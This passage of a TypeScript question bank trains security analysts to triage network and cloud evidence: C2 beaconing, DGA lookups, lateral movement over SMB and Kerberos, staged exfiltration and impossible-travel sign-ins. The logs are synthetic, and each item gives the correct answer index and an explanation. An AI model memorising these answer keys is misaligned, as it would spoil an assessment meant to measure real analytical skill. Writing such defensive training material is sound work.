            'baseline for WS-FIN-12: peak upload 40 MB/day, business hours',
            'filestash.io: personal file-sync service — not on the company SaaS list',
            'owner: WS-FIN-12 = payroll workstation, single assigned user',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'The proxy log shows one internal host making thousands of short POST connections to the SAME web address all afternoon — during business hours, with normal-looking HTTPS. What is the correct L1 read?',
    options: [
      'Normal user activity — a person uploading files all afternoon is plausible; close the alert',
      'Escalate as suspected C2 or exfil-by-proxy: thousands of uniform short POSTs (same destination, same size, all afternoon) at machine cadence is automation — a human clicking in a browser never produces uniform volume, and the business-hour timing is chosen by the malware author to blend, not by a user. Record count/size/destination and escalate for L2 — this could be beaconing with task data or slow exfil, which the wire side will settle',
      'Escalate as a DDoS the company is participating in — many connections means an attack in progress',
      'Close as an approved backup agent — short POSTs are how cloud sync tools work',
    ],
    answer: 1,
    explain: 'Uniform volume over hours is the machine signature: same destination, same-size messages, no human burstiness. The honest L1 framing is "automation to one external destination — C2 or exfil, L2 to differentiate": POSTs CAN be a sync tool (which is why the escalation must state the pattern, not the verdict), but an unlisted destination with all-afternoon machine cadence is not on any approval list. Business-hours blending is deliberate tradecraft, and DDoS readings have the direction wrong — this is one internal host sending, not receiving a flood.',
    caseFile: {
      scenario: 'The "high connection count" alert fired at 16:20 on a workstation in operations.',
      artifacts: [
        {
          label: 'Proxy log aggregation, 13:00–16:20 UTC (synthetic training data)',
          kind: 'proxy',
          content: [
            'WS-OPS-19 → api.taskbridge-io.net:443   POST × 2,847  13:02–16:20',
            'request size: 1,412 bytes ± 6 · response size: 88 bytes',
            'interval: every 4 seconds ± 1 · user context: none (no browser session open)',
            'domain registered: 9 days ago · not on the company SaaS allowlist',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Triage Decisions',
    q: 'The firewall log shows an internal host reaching a known-malicious IP address ONCE, at 02:14, and never again. What is the honest L1 disposition?',
    options: [
      'One blocked or isolated event with no repetition is noise — close the alert with no notes',
      'Escalate anyway, with the right framing: a single connection to a KNOWN-BAD IP (per the intel feed) from an internal host at 02:14 is a compromise-indicator until explained — malware makes one connection when it fails, beacons make many when they succeed, and the ONCE could be either. The escalation states: host, IP, intel-reference, time, and "single event — needs endpoint check". The L1 does not decide compromise; it refuses to wave off known-bad contact',
      'Automatically isolate the host — one connection to a malicious IP is confirmed compromise and containment must be immediate',
      'Ask the user of the workstation what they did at 02:14 and close if they say nothing happened',
    ],
    answer: 1,
    explain: 'The L1 judgment discipline: known-bad contact is never "noise by count" — one packet to a sinkhooled C2 is how a FAILED implant looks, and dismissing singletons is exactly the gap that orphaned malware lives in. Equally, one connection does not justify unilateral isolation (no scope established yet). The correct move is the escalation with the evidence trio (host + IP + intel source) and an explicit request for an endpoint check, because the L2/L3 decision needs the host-side story, not the analyst\u2019s guess.',
    caseFile: {
      scenario: 'The intel-tagged firewall alert fired overnight: one internal host, one known-malicious destination.',
      artifacts: [
        {
          label: 'Firewall log + intel context (synthetic training data)',
          kind: 'firewall',
          content: [
            '02:14:37  ALLOW  TCP  WS-FIN-12 → 45.33.10.22:443  147 bytes',
            'intel feed: 45.33.10.22 = "Emotet-family C2, sinkholed 14 days ago" (confidence: high)',
            'no prior or subsequent connections from WS-FIN-12 to this IP',
            'host baseline: WS-FIN-12 online, no other alerts tonight',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'DNS logs below show one host querying a single external domain at machine-fixed intervals all night — every response answered, all sizes equal. What is the correct L1 read of the DNS CHANNEL itself?',
    options: [
      'The DNS is fine — queries are answered, sizes are normal; only the QUANTITY is odd, and quantity alone is not an escalation',
      'Escalate as suspected C2-over-DNS: a fixed-interval (90s), fixed-size, single-domain query loop overnight — from a host with no business reason to run any DNS-regular process — is a command channel pattern (queries carry the check-in; answers may carry instructions). The channel is regular by DESIGN because the malware polls. Note the interval + domain + host and escalate; L2 confirms by correlating query sizes with response content',
      'Escalate as a DNS amplification attack FROM the company — the outbound query volume means we are attacking someone',
      'A misconfigured device polling a time server — DNS-based NTP polling looks exactly like this; close it',
    ],
    answer: 1,
    explain: 'The tell is the METRONOME on a channel that humans use interactively: DNS from a workstation is bursty (page loads fire bursts, then quiet); a 90-second fixed-interval single-domain loop with constant sizes is a program polling — i.e., C2 riding DNS, which is precisely why the escalation matters even though every query "succeeded normally". An amplification attack is a different shape (one source, MANY targets, spoofed); the NTP reading fails because NTP does not ride DNS.',
    caseFile: {
      scenario: 'The nightly DNS-volume report flagged one host with an unusual overnight pattern.',
      artifacts: [
        {
          label: 'DNS query log, 01:00–05:00 UTC (synthetic training data)',
          kind: 'dns',
          content: [
            '01:00:01  A?  sync-mm-stats.net  → OK  (query 47 bytes, answer 61)',
            '01:01:31  A?  sync-mm-stats.net  → OK  (query 47 bytes, answer 61)',
            '01:03:01  A?  sync-mm-stats.net  → OK  (query 47 bytes, answer 61)',
            'interval: exactly 90 seconds for 4 hours · 160 queries · zero other DNS from host',
            'host: WS-OPS-19 · no browser session recorded overnight',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Triage Decisions',
    q: 'A port scan hits the company\u2019s WEB SERVER from one external IP at 03:00 — 400 probes in 10 minutes, all to ports that are closed. Nothing succeeded. What is the honest L1 disposition?',
    options: [
      'Close as noise — internet-facing servers get scanned constantly; blocked probes with no success are the internet\u2019s background weather',
      'Log it and check the pattern\u2019s shape, then close or escalate on one specific fact: routine random internet scanning comes from scattered sources against common ports; a focused 400-probe sweep from ONE IP against UNUSUAL ports (1433, 5432, 9200, 6379 — database and backend ports no scanner should know exist) means targeted reconnaissance of THIS infrastructure, which merits an intel-check on the source and a note in the shift log even when nothing succeeded',
      'Escalate to P1 — any scan against production is an intrusion attempt and must be treated as an active incident',
      'Contact the ISP of the scanning IP and request abuse reports — that is the L1\u2019s duty on scanning alerts',
    ],
    answer: 1,
    explain: 'The L1 craft is reading the scan\u2019s SHAPE, not its existence: random background scanning is real and legitimately closable, but the port LIST tells you whether the scanner is spraying the internet or probing YOUR stack — backend/database ports on a web server\u2019s address is deliberate mapping (the precursor to a targeted exploit attempt). Nothing succeeded, so no incident — but the pattern deserves its shift-log entry and an intel lookup, because the NEXT contact from that IP will be the one that matters.',
    caseFile: {
      scenario: 'The IDS "external port sweep" alert fired at 03:11 against the public web tier.',
      artifacts: [
        {
          label: 'Firewall deny log + alert context (synthetic training data)',
          kind: 'firewall',
          content: [
            '03:00–03:10  203.0.113.51 → www-prod-01 (203.0.113.9)  400 probes',
            'ports probed: 22, 1433, 5432, 6379, 9200, 8443, 3389, 5900',
            'results: ALL closed/reset · no successful connections',
            'web server exposure: 80/443 only (not probed at all)',
            'source IP 203.0.113.51: no prior history in our logs',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'The connection log below shows an internal host making regular HTTPS connections that each last exactly 30 minutes, one after another, all night. What is the honest L1 read?',
    options: [
      'Idle keepalive sessions — browsers hold connections open; 30-minute sessions are the TCP default; close it',
      'Escalate as suspected C2 with long-dwell sessions: back-to-back 30-minute sessions from one host to rotating destinations, at exact duration, all night — the constant duration is the tell (real browsing varies wildly; a session-shaped C2 channel holds a fixed window per check-in). State the pattern precisely (duration constancy + destination rotation + overnight window) and let L2 pull the TLS fingerprints',
      'A VPN connection — a corporate VPN holds 30-minute re-keys and this is the remote worker\u2019s night shift; close it',
      'Evidence of a failed update loop — the sessions are retries of a download that keeps timing out; escalate to the endpoint team only',
    ],
    answer: 1,
    explain: 'The shape-read: identical session durations at machine precision across rotating destinations is a control loop, not usage — browsers produce a huge variance of session lengths (some 2 seconds, some hours). The escalation should carry exactly what makes it suspicious (duration constancy, destination rotation, overnight window, no user session), because those are the facts L2 will use to fingerprint the channel. The VPN answer is plausible-sounding and wrong unless the destination is the company\u2019s own VPN concentrator — which the log\u2019s destination rotation rules out.',
    caseFile: {
      scenario: 'The "long-session anomaly" dashboard tile fired on a workstation nobody was using overnight.',
      artifacts: [
        {
          label: 'Connection log, WS-OPS-19, 22:00–06:00 (synthetic training data)',
          kind: 'netflow',
          content: [
            '22:00:11 → srv-77.mm-coll.net:443   session 00:30:00  2.1 KB',
            '22:30:11 → srv-77.mm-coll.net:443   session 00:30:00  2.1 KB',
            '23:00:11 → alt-12.mm-coll.net:443   session 00:30:00  2.1 KB',
            '23:30:11 → alt-14.mm-coll.net:443   session 00:30:00  2.1 KB',
            'pattern: every 30 min, rotating destinations under one parent domain, all night',
            'host context: no interactive session logged 21:30–07:00',
          ].join('\n'),
        },
      ],
    },
  },
]
// ---------------- NET-401 @ L2/L3 (+5 each) — deep wire investigations ----------------

const INV_WIRE_L2X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — C2 Reconstruction',
    q: 'The Zeek logs below show one external domain resolved by one host, then contacted with fixed-interval HTTPS of small fixed size. Which reconstruction is defensible, and which check confirms it?',
    options: [
      'Benign software telemetry — fixed-interval HTTPS is how update checkers behave; close it',
      'Consistent C2 beaconing: DNS resolves a fresh subdomain per session (domain-fronting-like rotation), then HTTPS at fixed 60s cadence with small constant payloads — the confirming check is TLS JA3/JA4 fingerprinting plus the SNI/destination history: a benign updater contacts the SAME host with varied payloads; a beacon shows rotation plus constancy',
      'Data exfiltration — the small constant payloads are chunks of a larger archive; escalate as P1 exfil',
      'A load balancer health check — the periodicity proves the traffic is infrastructure monitoring, not malware',
    ],
    answer: 1,
    explain: 'The two-part signature (rotating destination, metronomic cadence + constant payload size) is the C2 handshake pattern: check-ins are small and identical because the commands are small and scheduled. The decisive confirmation at L2 is the TLS-layer fingerprint: JA3/JA4 on the beacon sessions against the known-benign client set, plus SNI history for rotation. Exfiltration runs the opposite shape (large, escalating or burst-egress); health checks do not originate from workstations.',
    caseFile: {
      scenario: 'The NDR tool flagged "periodic HTTPS, rotating SNI" on WS-MKT-08. You pulled the DNS and Zeek records.',
      artifacts: [
        {
          label: 'DNS queries, WS-MKT-08 (synthetic training data)',
          kind: 'dns',
          content: [
            '14:00:01  A?  a7.mm-cdn-stats.net  → 203.0.113.99',
            '14:01:02  A?  b3.mm-cdn-stats.net  → 203.0.113.99',
            '14:02:01  A?  c9.mm-cdn-stats.net  → 203.0.113.99',
            'pattern: new subdomain each minute, same A record',
          ].join('\n'),
        },
        {
          label: 'Zeek conn.log excerpt (synthetic training data)',
          kind: 'zeek',
          content: [
            '14:00:02  WS-MKT-08  203.0.113.99:443  189 bytes  61s  ssl "mm-cdn-stats.net"',
            '14:01:03  WS-MKT-08  203.0.113.99:443  189 bytes  61s  ssl "mm-cdn-stats.net"',
            '14:02:02  WS-MKT-08  203.0.113.99:443  189 bytes  61s  ssl "mm-cdn-stats.net"',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'The IDS below fired on SMBv1 exec patterns between two workstations. What does the evidence establish, and what is the next pivot?',
    options: [
      'Established: lateral movement via SMBv1 with PsExec-style remote execution; next pivot: the credential — check 4624 Type-3 logons for the destination host, then the SOURCE host\u2019s process history to find how the credential arrived (phishing chain), because the wire proves the movement but not the origin',
      'Established: a file share migration in progress, since SMB between workstations is a common admin task; close as authorized change',
      'Established: nothing — IDS alerts on SMB are notorious false positives and cannot support any conclusion',
      'Established: ransomware propagation over SMB — the exec pattern is how crypto-locked files move; isolate both hosts as P1 destructive',
    ],
    answer: 1,
    explain: 'The wire evidence (SMBv1 write + remote service exec + admin$ share touch from a workstation that is not an admin tool) establishes the movement happened; it does NOT establish where the credential came from — that is always the next pivot (auth logs on destination, process history on source). Calling it authorized admin work without a change record is hope, not triage; calling it ransomware invents a fact the packets do not carry; and IDS-on-SMB alerts are corroborated here by the share and service specifics.',
    caseFile: {
      scenario: 'IDS rule "ET SMBv1 susp exec" fired twice on the same host pair within a minute.',
      artifacts: [
        {
          label: 'IDS alert context (synthetic training data)',
          kind: 'other',
          content: [
            '14:12:41  [**] [1:2010937:3] ET SCAN Suspected SMBv1 Large Scale Scan [**]',
            '14:13:02  [**] [1:2822014:2] ET NETBIOS DCERPC ISystemActivator bind [**]',
            '          10.44.2.31:49152 → 10.44.9.18:445  TTL 128  len 144',
            'context: 10.44.2.31 = WS-OPS-19 (workstation, no admin role on record)',
            'context: 10.44.9.18  = WS-HR-02 (workstation, different department)',
          ].join('\n'),
        },
        {
          label: 'Zeek smb.log excerpt (synthetic training data)',
          kind: 'zeek',
          content: [
            '14:13:02  WS-OPS-19 → WS-HR-02  share: \\\\WS-HR-02\\ADMIN$  op: WriteFile',
            '14:13:05  WS-OPS-19 → WS-HR-02  share: \\\\WS-HR-02\\ADMIN$  op: OpenFile (svc.exe)',
            '14:13:07  WS-OPS-19 → WS-HR-02  service: "Msvvce" start (request, OK)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Exfiltration Reconstruction',
    q: 'The flow record below shows a 2-hour egress pattern from a database server. Which reading fits ALL the evidence, and which single check arbitrates?',
    options: [
      'Nightly analytics export — database servers legitimately push large data to processing partners overnight; close with the batch job name if one exists',
      'Suspected staged exfiltration at throttle: 20 GB moved in fixed 100 MB chunks at 60s spacing — sized and paced to look like a backup. The arbitrating check is the destination-side business relationship (whois age + company SaaS list + the transfer\u2019s business owner): an unlisted 11-day-old domain receiving 20 GB answers it, whatever the pattern resemblance to a backup',
      'A DDoS attack against the company — the sustained outbound volume is part of an incoming flood',
      'A misconfigured replication pair — the fixed chunking means the DB is syncing to its standby node; escalate to the DBA queue only',
    ],
    answer: 1,
    explain: 'The craft here is separating LOOKS-LIKE-BACKUP from IS-BACKUP: chunked, paced, overnight transfers mimic scheduled jobs, which is exactly why staging tooling adopts the shape. The arbitrator is fit-for-business — a destination nobody claimed, registered 11 days ago, has no possible job to run. Volume alone indicts nothing; volume + unowned destination indicts everything. The DDOS and replication readings both fail on direction and destination novelty.',
    caseFile: {
      scenario: 'DB-PRD-05 tops the egress report. The pattern looks scheduled — you pulled the flows to decide.',
      artifacts: [
        {
          label: 'NetFlow, DB-PRD-05 egress 02:00–04:00 UTC (synthetic training data)',
          kind: 'netflow',
          content: [
            '02:00:11 → 198.51.100.77:443  100.2 MB  duration 00:00:58',
            '02:01:11 → 198.51.100.77:443  100.1 MB  duration 00:00:58',
            '(repeat × 47, identical spacing and size)',
            '04:00:53 → 198.51.100.77:443  100.3 MB  duration 00:00:57   ← last',
            'total: 20.1 GB · whois age of destination domain: 11 days · not on SaaS allowlist',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Network Telemetry Gaps',
    q: 'The endpoint team confirms malware ran on WS-FIN-12, but the NDR platform shows almost nothing for that host. What explains the gap, and what is the fix that matters?',
    options: [
      'The malware disabled logging remotely — a counter-forensics feature; nothing can be done about hosts that erase their tracks',
      'A coverage gap: WS-FIN-12 sits on a spur VLAN whose switch uplink never carried the NDR sensor\u2019s mirror port — the host has no flow visibility by TOPOLOGY, not by attacker action. The fix that matters is a coverage map (which VLANs/subnets feed the NDR at all) because the same blind spot hides every other compromised host in that segment, not just this one',
      'The NDR platform crashed overnight and dropped this host\u2019s records specifically; restart the appliance and the data will re-ingest',
      'Encrypted traffic hides from flow analysis — HTTPS sessions simply do not appear in NetFlow; the gap is architectural and permanent',
    ],
    answer: 1,
    explain: 'When the endpoint says YES and the network says NOTHING, the network is blind, not silent-evil: the single-host pattern (one VLAN missing) points at a tap/span coverage hole, and the response is mapping coverage against the IP space — the DUAL-team lesson is that "we have NDR" is a claim about subnets, not about the enterprise. Encrypted traffic still produces flows (metadata survives TLS); remote log-wiping does not un-collect records already shipped to a sensor; and there is no appliance that selectively loses exactly one host\u2019s history.',
    caseFile: {
      scenario: 'EDR quarantined a stealer on WS-FIN-12 with a 90-minute run window; the NDR has 3 records for the same window.',
      artifacts: [
        {
          label: 'Coverage comparison (synthetic training data)',
          kind: 'other',
          content: [
            'EDR: WS-FIN-12 active 01:00–01:30 UTC (7 process events, C2 domains resolved)',
            'NDR: WS-FIN-12 01:00–01:30 → 3 flow records total (expected: hundreds)',
            'NDR coverage map: core VLANs 10.20/16, 10.44/16 — mirrored; 10.66/16 — NO TAP',
            'WS-FIN-12 address: 10.66.4.12 (the spur VLAN)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Lateral Movement on the Wire',
    q: 'The Zeek records below show Kerberos and then remote-service creation from a workstation to a server. What is the correct reading of the protocol sequence?',
    options: [
      'The workstation authenticated and ran a service on the server — but that is standard Windows admin behavior (Kerberos → service create), so the wire alone does not indict; the indictment comes from the ASYMMETRY: workstations do not administer servers, and this pair has no admin relationship on record. Escalate on the relationship violation, not on the protocols',
      'Kerberos followed by service creation is a password-spray signature; the server is brute-forcing the workstation\u2019s accounts',
      'The sequence proves a Kerberos golden ticket — the presence of KRB-traffic plus a service is the classic forged-ticket pattern',
      'Nothing — Zeek flags every Kerberos + service pair on a domain; this is the platform\u2019s highest-volume benign alert',
    ],
    answer: 0,
    explain: 'The L2 discipline on wire lateral movement: the protocols (Kerberos auth → DCERPC → service creation) are individually legitimate and constantly seen — what makes THIS sequence movement is the role violation (workstation administering a server it has no relationship with, at a time no change covers). Over-claiming "golden ticket" from ordinary Kerberos traffic is the classic wire-reading error; password spray produces FAILURE patterns, not authenticated service installs.',
    caseFile: {
      scenario: 'Zeek\u2019s dce_rpc.log shows a service-create binding between two hosts with no admin relationship.',
      artifacts: [
        {
          label: 'Zeek krb.log + dce_rpc.log (synthetic training data)',
          kind: 'zeek',
          content: [
            '22:41:03  krb.log:  WS-OPS-19 → DC01  TGS-REQ svc-host-farm (cipher: aes256)',
            '22:41:04  krb.log:  WS-OPS-19 → WS-SRV-02  AP-REQ (auth ok)',
            '22:41:05  dce_rpc.log:  WS-OPS-19 → WS-SRV-02  opnum: 30 (NetrRemoteCreate)',
            'relationship record: WS-OPS-19 ↔ WS-SRV-02 — no prior 90-day history, no change ticket',
          ].join('\n'),
        },
      ],
    },
  },
]

const INV_WIRE_L3X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — C2 Reconstruction',
    q: 'You have encrypted C2 with jitter, domain rotation, and a DGA. Reconstruct the channel from the evidence below: what is the actual tell that survives all the evasion?',
    options: [
      'Nothing survives — jitter plus rotation plus DGA defeats correlation at the network layer; declare the wire blind and rely on endpoint',
      'The DNS side of the DGA: the NXDOMAIN pattern is the tell that survives — rotating successful lookups are hideable, but a DGA must QUERY many non-existent domains to find its live C2, and the NXDOMAIN rate per host is a statistical signature no jitter or rotation touches. Reconstruct: DGA NXDOMAIN burst → the one resolution that succeeds → the C2 session that follows within seconds',
      'The TLS SNI values — reading the server names in the handshake breaks domain rotation because the CA list is stable',
      'Packet sizes — jittered beacons still have identical payload sizes, and payload size is the unforgeable C2 signal',
    ],
    answer: 1,
    explain: 'The durable reconstruction is the DGA\u2019s search cost: to find its rotating C2 among algorithmically-generated candidates, the malware MUST issue a burst of NXDOMAIN answers first — and that resolver-visible failure pattern (per-host NXDOMAIN rate, lexical structure of the labels) neither jitter, rotation nor TLS hides. The successful resolution inside the burst, followed within seconds by a session, is the channel. SNI is client-chosen (easily randomized); payload size survives jitter but NOT multi-protocol packing.',
    caseFile: {
      scenario: 'Hunt: a host shows sporadic HTTPS to new domains, no fixed cadence. You pulled the full DNS side to reconstruct.',
      artifacts: [
        {
          label: 'DNS log, WS-OPS-19 (synthetic training data)',
          kind: 'dns',
          content: [
            '11:00:01  A?  xk7f2.mm-apps-net.com     NXDOMAIN',
            '11:00:01  A?  q3v9p.mm-apps-net.com     NXDOMAIN',
            '11:00:02  A?  z8m1r.mm-apps-net.com     NXDOMAIN',
            '11:00:02  A?  h4j6w.mm-apps-net.com     → 203.0.113.99  OK',
            '11:00:04  conn: WS-OPS-19 → 203.0.113.99:443  (ssl, 213 bytes, 44s)',
            'rate context: host NXDOMAIN baseline 2–4/day · this burst: 27 in 60s',
          ].join('\n'),
        },
        {
          label: 'Zeek conn.log for the same window (synthetic training data)',
          kind: 'zeek',
          content: [
            '11:00:04  WS-OPS-19 → 203.0.113.99:443  213 B  44s   ssl',
            '11:12:19  WS-OPS-19 → 198.51.100.77:443  189 B  31s   ssl  (next rotation)',
            '11:29:52  WS-OPS-19 → 203.0.113.88:443  213 B  58s   ssl  (next)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Detection Tuning',
    q: 'A beacon detection tuned for 60s±5s cadence missed the adversary\u2019s 55-minute jittered beacon. What is the correct engineering response to the miss, given the fired-rule analytics below?',
    options: [
      'Widen the cadence window until any interval matches — coverage of all cadences is the goal; precision costs are acceptable',
      'Model the channel, not the number: the missed beacon\u2019s detectable invariant was not its cadence but the (destination-IP, JA3/JA4) pair reused across 55-minute gaps — session-duration and fingerprint constancy survive arbitrary inter-arrival jitter. Rebuild the detection on stable per-channel features and let cadence rules catch only the lazy adversary',
      'The miss proves cadence detections are worthless — retire the family and rely on threat-intel block lists alone',
      'The adversary must have insider knowledge of the exact rule thresholds; the response is a counterintelligence investigation into the leak',
    ],
    answer: 1,
    explain: 'The engineering lesson of a jitter miss: any detection keyed on a value the adversary controls (when to call) degrades on purpose, while features fixed by the channel\u2019s implementation (same destination/fingerprint tuple across sessions) survive evasion effort. Widening the cadence window floods the queue for marginal recall — the trade was already failing at ±5s; block lists decay with rotation and were never the safety net.',
    caseFile: {
      scenario: 'Post-incident: the AAR shows the C2 ran for 3 weeks at 55-minute jittered intervals under a 60s cadence rule.',
      artifacts: [
        {
          label: 'Rule analytics + incident ground truth (synthetic training data)',
          kind: 'other',
          content: [
            'rule "beacon-60s": fires/day 340 (FP: update checkers, agents) · precision 0.02',
            'incident C2: sessions every 55 ± 3 min, 3 destinations rotated daily',
            'per-session invariants: JA4 fingerprint identical across all 118 sessions',
            '                   session byte-size identical ±2% across sessions',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'Suspected QUIC-based C2: the adversary\u2019s traffic rides HTTP/3 to a legitimate-CDN front. Which reconstruction approach finds it, given a capture too large to read by eye?',
    options: [
      'Deep-packet inspection of the QUIC streams — decrypting HTTP/3 is the only way to see the C2 and the SOC has the CDN\u2019s cooperation',
      'Statistical QUIC flow analysis: group by (SNI, destination IP) and compare inter-arrival distributions against the CDN\u2019s baseline web-session shape — C2 riding QUIC still produces regularity that browser traffic never shows (session-initiation rate, stream counts per connection, and bytes-per-stream uniformity). The reconstruction is behavioral because the payload is unreadable',
      'Block QUIC at the firewall — HTTP/3 is new and unnecessary; forcing the adversary back to TCP where the SOC\u2019s tools work is a network-layer response to a protocol-layer problem',
      'Rely on the CDN\u2019s abuse team exclusively — the traffic is on their network and only their logs can see it',
    ],
    answer: 1,
    explain: 'QUIC C2 reconstruction is a statistics problem, not a reading problem: the payload is encrypted by design, but the SHAPE of C2 (regular session initiations, uniform streams, fixed sizes) differs from browser traffic (bursty, variable, human-paced) in ways visible in flow metadata alone. Blocking QUIC trades away the visibility you still have (meta survives encryption) and just relocates the adversary; the CDN-abuse path is real but slow — it supplements, never replaces, the SOC\u2019s own reconstruction.',
    caseFile: {
      scenario: 'The intel report says the sector\u2019s current actor tunnels C2 over QUIC to a major CDN. You have a 40 GB capture and Zeek\u2019s http3.log.',
      artifacts: [
        {
          label: 'Zeek http3.log grouped by SNI (synthetic training data)',
          kind: 'zeek',
          content: [
            'SNI cdn-asset.net  sessions: 14,210  stream-count/session μ=3.2  inter-arrival: bursty',
            'SNI cdn-asset.net  sessions (one host): 118  stream-count μ=1.0  inter-arrival: 55min ±3',
            'bytes-per-stream (that host): 211 ±4  · browser baseline: 8–420,000, highly variable',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Coverage Gaps',
    q: 'The IPv6 enablement project closed 312 of 340 subnets. The intrusion evidence below shows the actor using IPv6 in a dark subnet. What is the priority finding, and what is the correct systemic fix?',
    options: [
      'The finding is an IPv6 technical debt ticket — the actor used an unmonitored protocol family; the fix is completing the IPv6 monitoring rollout in the remaining 28 subnets',
      'The finding is dual-stack blind spots as an intrusion technique: the actor deliberately ran an IPv6-only path inside an IPv4-monitored estate — the systemic fix is coverage enforcement against BOTH families (detect any host with v6 enabled but unmonitored, and alarm on new v6-capable devices), not a ticket queue that eventually finishes the rollout',
      'The finding is that IPv6 must be disabled enterprise-wide — the protocol is inherently unmonitorable and enabling it is a vulnerability',
      'The finding is a host-specific compromise; the fix is rebuilding the affected host, since IPv6 was merely how it talked',
    ],
    answer: 1,
    explain: 'The L3 reading of a monitoring gap weaponized by an adversary: the vulnerability is not the protocol, it is the DELTA between enabled and monitored — and dual-stack estates have two such deltas (v4 and v6) that finish at different times. The systemic fix makes the gap itself alertable (a host speaks v6 that the NDR cannot see → alarm), because the remaining 28 subnets are a permanent temptation otherwise. Disabling v6 is a policy decision that pretends the gap away; a rebuild addresses the symptom host only.',
    caseFile: {
      scenario: 'The AAR shows the actor persisted 40 days over an IPv6-only channel in a subnet the v6 project had not reached.',
      artifacts: [
        {
          label: 'AAR excerpt + coverage data (synthetic training data)',
          kind: 'other',
          content: [
            'actor channel: host fd00:4f:2a::19 → 2001:db8:99::443, IPv6-only, 40 days',
            'NDR: v4 monitored on 340/340 subnets · v6 monitored on 312/340',
            'the host: dual-stack, v6 enabled by default image, sits in subnet 10.66/16-equivalent (v6-unmonitored)',
            'detection attempt history: 0 alerts fired during the 40 days',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Incident Reconstruction',
    q: 'The evidence set below spans four sources across 40 minutes. Which statement is the correct full-incident reconstruction, stated with its evidentiary limits?',
    options: [
      'Phishing at 22:41 led to C2 at 22:52, which led to lateral movement at 23:14 and exfil at 23:19 — all four facts are established by the four sources respectively, and the reconstruction is complete',
      'The chain is established WITH limits: the phishing→C2 link is INFERRED (the C2 process\u2019s parentage is consistent with the mail-delivered attachment, but no direct process telemetry bridges the 11-minute gap), the C2→lateral link is ESTABLISHED (the credential appears in the destination\u2019s auth events 90 seconds after the C2 session commands), and the exfil volume is KNOWN but its content is NOT (encrypted egress — the archive name exists, its contents are inferred from the staging path). A defensible reconstruction states each link\u2019s strength, not a flat "complete"',
      'The evidence is inconclusive about the intrusion chain — without direct process telemetry bridging every step, no causal chain can be claimed and the incident must be reclassified as suspicious-only',
      'The reconstruction is complete INCLUDING the exfil contents — the archive listing was captured by the EDR and closes the content question',
    ],
    answer: 1,
    explain: 'Senior reconstruction discipline: every link gets a strength grade, and the strongest version states them explicitly — established (same evidence, tight timing), inferred (consistent timing, missing bridge), or unknown (encrypted egress hides content; staging path suggests scope). Inflating the chain to "complete" invites wrong scoping decisions; deflating to "inconclusive" discards three genuinely established facts; and the EDR captured the archive NAME, not its contents.',
    caseFile: {
      scenario: 'The IR timeline must be written for the board. You have the four evidence sets and their gaps.',
      artifacts: [
        {
          label: 'Evidence summary (synthetic training data)',
          kind: 'other',
          content: [
            '22:41  mail gateway: .xlsm attachment delivered + opened (user click confirmed)',
            '22:52  EDR: stage2.exe spawns, C2 session to 203.0.113.99 (parent: cmd ← EXCEL chain, 11-min gap unbridged)',
            '23:14  dest-host 4624: stolen svc cred authenticates 90s after C2 session requests "credential check"',
            '23:19  NetFlow: 1.1 GB egress, TLS; EDR: rar staging "finance-share" (name captured, contents encrypted)',
          ].join('\n'),
        },
      ],
    },
  },
]

// ---------------- CLOUD-401 @ L2/L3 (+5 each) ----------------

const INV_CLOUD_L2X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Cloud Sign-in Evidence',
    q: 'The sign-in log below shows an impossible-travel pattern plus a legacy-auth flag. What is the correct L2 read on what the evidence establishes?',
    options: [
      'Impossible travel proves account compromise — the MFA flag in the log confirms the attacker has the second factor; escalate as P1 and reset both factors',
      'Established: an interactive sign-in succeeded from Bucharest 3h11m after a legitimate sign-in from Lagos, using legacy basic authentication (which BYPASSES modern MFA enforcement). The correct read is conditional: IF the user is stationary in Lagos (confirm via their device IP history), the Bucharest session is credentialed access WITHOUT MFA through the legacy path — so the response is blocking legacy auth + revoking sessions + resetting the password, and the "has MFA" claim is unsupported: legacy auth never challenged it',
      'The pattern is a VPN artifact — the user\u2019s corporate VPN egresses through Bucharest, and the flag is a coincidence; close the alert',
      'The legacy-auth flag proves an on-prem service account — the sign-in is from Exchange ActiveSync, is expected behavior, and needs no action',
    ],
    answer: 1,
    explain: 'The evidence chain: two interactive sign-ins at impossible relative speed, the second via basic auth — the protocol family that predates Conditional Access MFA enforcement. What is ESTABLISHED: a credential worked from Bucharest without a modern MFA challenge (the log\u2019s "MFA: none applied" on a basic-auth session is expected, not evidence of stolen factors). The correct next checks: user\u2019s stationary location (device IPs) to rule out travel/VPN; then revoke + block legacy auth. Calling it "proven factor theft" overstates; calling it a VPN artifact without checking the egress history is the exact close-that-was-an-intrusion failure mode.',
    caseFile: {
      scenario: 'The identity platform raised "impossible travel" on a finance user at 09:20.',
      artifacts: [
        {
          label: 'Sign-in log (synthetic training data)',
          kind: 'entra',
          content: [
            '09:04  sign-in OK  user: a.okafor@northwind  IP 41.203.88.14 (Lagos, NG)',
            '        client: Browser  auth method: MFA (app push)  device: corp-managed',
            '09:15  sign-in OK  user: a.okafor@northwind  IP 188.24.15.9 (Bucharest, RO)',
            '        client: IMAP/SMTP  auth: legacy/basic  MFA: not applied',
            '        status: success · conditional access: not evaluated (legacy path)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Tenant Compromise',
    q: 'The audit log below shows a consent grant to a third-party app with full mailbox read. What does the evidence establish, and what is the first containment action?',
    options: [
      'The user installed a malicious app; the tenant is compromised via OAuth. First action: delete the user\u2019s account',
